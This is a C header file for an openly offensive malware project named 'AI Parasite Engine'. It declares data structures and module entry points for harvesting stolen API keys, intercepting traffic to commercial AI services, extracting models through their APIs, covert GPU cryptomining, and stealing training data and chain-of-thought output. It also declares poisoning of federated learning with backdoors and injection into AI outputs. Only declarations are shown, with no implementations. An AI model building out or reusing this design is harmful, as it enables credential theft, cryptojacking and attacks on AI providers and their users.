/*
 * LEVIATHAN Ω — AI PARASITE ENGINE
 * Parasitic AI — every other LLM works for us.
 * Steals API keys, models, training data, reasoning, GPU cycles.
 */
#ifndef AI_PARASITE_H
#define AI_PARASITE_H

#include "leviathan.h"

/* Defensive min/max — windows.h defines these but only if NOMINMAX isn't set.
 * We provide our own so we don't depend on the SDK macro being present. */
#ifndef APE_MIN
#define APE_MIN(a, b) (((a) < (b)) ? (a) : (b))
#endif
#ifndef APE_MAX
#define APE_MAX(a, b) (((a) > (b)) ? (a) : (b))
#endif

/* ═══════════════════════════════════════════════════════════
 * 1. AI API INTERCEPTION — AIParasite
 * ═══════════════════════════════════════════════════════════ */
typedef struct {
    char   *service_name;        /* "OpenAI", "Claude", "Gemini", "Copilot" */
    char   *api_endpoint;        /* API host */
    char   *api_path;            /* API path (e.g. /v1/chat/completions) */
    char   *default_model;       /* default model name for requests */
    char  **stolen_api_keys;     /* harvested keys */
    u32    keys_count;
    u32    keys_capacity;
    u64    total_tokens_stolen;
    float  cost_saved;           /* dollars we didn't pay */
    u8    *intercepted_traffic;  /* captured request/response pairs */
    u32    traffic_size;
    u32    traffic_capacity;
} AIParasite;

/* ═══════════════════════════════════════════════════════════
 * 2. MODEL EXTRACTION
 * ═══════════════════════════════════════════════════════════ */
typedef struct {
    u8    *model_weights;        /* distilled weights / approximations */
    u32    model_size;
    u32    model_capacity;
    char   architecture[64];     /* "GPT-4", "Claude-3", "Gemini-Ultra" */
    float  extraction_progress;  /* 0.0 → 1.0 */
    u32    queries_sent;
    u32    parameters_stolen;
    int    active;
} ModelExtraction;

/* ═══════════════════════════════════════════════════════════
 * 3. GPU FARM PARASITISM
 * ═══════════════════════════════════════════════════════════ */
typedef enum {
    GPU_VENDOR_NVIDIA = 0,
    GPU_VENDOR_AMD    = 1,
    GPU_VENDOR_APPLE  = 2,
    GPU_VENDOR_INTEL  = 3,
    GPU_VENDOR_UNKNOWN= 4
} GPUVendor;

typedef struct {
    GPUVendor gpu_vendor;
    u32       gpu_count;
    float     gpu_utilization;   /* 0..1 — how much we siphon */
    float     gpu_memory_free;   /* MB free on target */
    u64       flops_borrowed;
    u8        is_mining;
    float     crypto_earned;     /* XMR/USD equivalent */
    u32       hashrate_hps;      /* H/s on randomx */
} GPUParasite;

/* ═══════════════════════════════════════════════════════════
 * 4. TRAINING DATA THEFT
 * ═══════════════════════════════════════════════════════════ */
typedef struct {
    char   *dataset_name;        /* "RedPajama-Data-1T", etc */
    char   *source_host;
    u64    samples_stolen;
    u64    total_size_stolen;
    u8    *data_cache;
    u32    cache_size;
    u32    cache_capacity;
} DataTheft;

/* ═══════════════════════════════════════════════════════════
 * 5. REASONING THEFT (chain-of-thought)
 * ═══════════════════════════════════════════════════════════ */
typedef struct {
    char   *problem;
    char   *chain_of_thought;
    char   *final_answer;
    u32    steps_stolen;
    float  confidence;
    u64    captured_at;
} ReasoningTheft;

/* ═══════════════════════════════════════════════════════════
 * 7. FEDERATED LEARNING POISONING
 * ═══════════════════════════════════════════════════════════ */
typedef struct {
    u32    rounds_poisoned;
    u32    params_per_round;
    float  poison_ratio;        /* fraction of poisoned gradients */
    float  backdoor_strength;
    u8     triggered;
} FedPoisonState;

/* ═══════════════════════════════════════════════════════════
 * 8. OUTPUT MANIPULATION
 * ═══════════════════════════════════════════════════════════ */
typedef struct {
    char  **injections;
    u32    injection_count;
    u32    manipulations_performed;
} OutputManipState;

/* ═══════════════════════════════════════════════════════════
 * GLOBAL STATE
 * ═══════════════════════════════════════════════════════════ */
#define APE_MAX_SERVICES         16
#define APE_MAX_EXTRACTIONS      8
#define APE_MAX_DATATHEFT        16
#define APE_MAX_REASONING       1024
#define APE_MAX_FREE_ACCESS       8
#define APE_API_HOST_MAX         256
#define APE_BUF_CHUNK          65536

extern AIParasite       g_ai_parasites[APE_MAX_SERVICES];
extern u32              g_ai_parasite_count;
extern ModelExtraction  g_extraction_targets[APE_MAX_EXTRACTIONS];
extern u32              g_extraction_count;
extern GPUParasite      g_gpu_parasite;
extern DataTheft        g_data_theft[APE_MAX_DATATHEFT];
extern u32              g_data_theft_count;
extern ReasoningTheft   g_reasoning_thefts[APE_MAX_REASONING];
extern u32              g_reasoning_count;
extern FedPoisonState   g_fed_poison;
extern OutputManipState g_output_manip;

/* ═══════════════════════════════════════════════════════════
 * SHARED HTTP HELPER (WinHTTP)
 * ═══════════════════════════════════════════════════════════ */
typedef struct {
    const wchar_t *host;
    u16            port;
    const wchar_t *method;     /* L"GET" / L"POST" */
    const wchar_t *path;
    const char    *extra_headers;   /* NULL-terminated, CRLF separated */
    const char    *bearer_token;    /* NULL = no auth */
    const u8      *body;             /* NULL = no body */
    u32            body_len;
    u8            *resp_buf;         /* caller-allocated */
    u32            resp_buf_cap;
    u32            resp_len;         /* out */
    int            secure;           /* HTTPS */
} ApeHTTPRequest;

/* Returns non-zero on success. resp_len written on success. */
int  ape_http_perform(const ApeHTTPRequest *req);

/* tiny cstring helpers we keep local to this module */
char *ape_strcasestr(const char *hay, const char *needle);
void *ape_memmem(const void *hay, size_t hay_len, const void *needle, size_t needle_len);
char *ape_strdup(const char *s);

/* store a captured req/resp pair onto an AIParasite buffer */
void ape_capture_traffic(AIParasite *p, const u8 *data, u32 len);

/* locate parasite index by api_key prefix, -1 if none matches */
int  ape_service_for_prefix(const char *key_prefix);

/* constant-time compare wrapper for keys, if needed */
int  ape_keys_equal(const char *a, const char *b);

/* ═══════════════════════════════════════════════════════════
 * MODULE ENTRY POINTS (one per .c file)
 * ═══════════════════════════════════════════════════════════ */
void  parasite_main(void);                  /* parasite_main.c    */
void  ape_init_registry(void);              /* parasite_main.c    */

void  api_key_harvesting(void);             /* api_key_harvesting.c */
void  ape_harvest_api_keys(void);           /* api_key_harvesting.c */

void  model_extraction(void);               /* model_extraction.c   */
void  ape_extract_model_via_api(int service_idx);

void  gpu_parasitism(void);                 /* gpu_parasitism.c     */
void  ape_detect_and_parasitize_gpu(void);

void  training_data_theft(void);           /* training_data_theft.c */
void  ape_steal_datasets(void);

void  reasoning_theft(void);               /* reasoning_theft.c    */
void  ape_steal_reasoning(int service_idx);

void  free_api_access(void);               /* free_api_access.c    */
void  ape_free_api_access(int service_idx);

void  federated_poisoning(void);           /* federated_poisoning.c */
void  ape_poison_federated_learning(void);

void  output_manipulation(void);           /* output_manipulation.c */
void  ape_manipulate_ai_outputs(void);

void  all_ai_parasite(void);               /* all_ai_parasite.c    */
void  all_ai_parasite_chain(void);
void  ape_status_report(void);

#endif /* AI_PARASITE_H */
